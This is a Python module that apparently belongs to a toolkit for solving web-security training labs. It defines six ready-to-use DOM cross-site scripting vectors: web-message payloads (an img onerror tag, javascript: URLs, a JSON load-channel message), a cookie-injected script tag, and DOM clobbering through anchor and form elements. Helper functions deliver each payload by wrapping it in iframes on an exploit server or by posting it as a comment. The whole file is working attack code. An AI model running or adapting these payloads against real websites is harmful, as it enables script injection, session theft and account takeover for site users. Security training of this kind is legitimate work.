from __future__ import annotations

import sys
from dataclasses import dataclass
from typing import Callable

from .. import comment
from ..exploit_server import publish

PRINT = "print()"


@dataclass
class Env:
    session: str | None
    lab: str
    exploit: str | None
    path: str
    deliver: bool


@dataclass
class Vector:
    name: str
    template: str
    deliver: Callable[["Env", str], str]

    def build(self, js: str = PRINT) -> str:
        return self.template.format(js=js)


def _iframe(src: str, onload: str) -> str:
    return f'<iframe src="{src}" onload="{onload}"></iframe>'


def _publish(ctx: Env, body: str) -> str:
    if not ctx.exploit:
        sys.exit("this vector needs an exploit server URL (pass it as the 2nd argument)")
    return publish(ctx.exploit, body, deliver=ctx.deliver)


def _web_message(ctx: Env, payload: str) -> str:
    msg = payload.replace('"', "&quot;")
    return _publish(ctx, _iframe(f"{ctx.lab}/", f"this.contentWindow.postMessage(`{msg}`,'*')"))


def _cookie(ctx: Env, payload: str) -> str:
    onload = f"if(!window.x){{this.src='{ctx.lab}/';window.x=1}}"
    return _publish(ctx, _iframe(f"{ctx.lab}{ctx.path}&{payload}", onload))


def _clobber_anchor(ctx: Env, payload: str) -> str:
    comment.post(ctx.lab, payload, path=ctx.path, session=ctx.session)
    comment.post(ctx.lab, "x", path=ctx.path, session=ctx.session)
    return f"{ctx.lab}{ctx.path}"


def _clobber_form(ctx: Env, payload: str) -> str:
    comment.post(ctx.lab, payload, path=ctx.path, session=ctx.session)
    body = _iframe(f"{ctx.lab}{ctx.path}", "setTimeout(()=>this.src=this.src+'#x',500)")
    return _publish(ctx, body)


WEB_MSG_MARKUP = Vector(
    "web-msg-markup",
    "<img src=1 onerror={js}>",
    _web_message,
)
WEB_MSG_JS_URL = Vector(
    "web-msg-js-url",
    "javascript:{js}//http:",
    _web_message,
)
WEB_MSG_JSON = Vector(
    "web-msg-json",
    '{{"type":"load-channel","url":"javascript:{js}"}}',
    _web_message,
)
COOKIE = Vector(
    "cookie",
    "'><script>{js}</script>",
    _cookie,
)
CLOBBER_ANCHOR = Vector(
    "clobber-anchor",
    '<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror={js}//">',
    _clobber_anchor,
)
CLOBBER_FORM = Vector(
    "clobber-form",
    "<form id=x tabindex=0 onfocus={js}><input id=attributes>",
    _clobber_form,
)

CANDIDATES = [WEB_MSG_MARKUP, WEB_MSG_JS_URL, WEB_MSG_JSON, COOKIE, CLOBBER_ANCHOR, CLOBBER_FORM]
BY_NAME = {v.name: v for v in CANDIDATES}
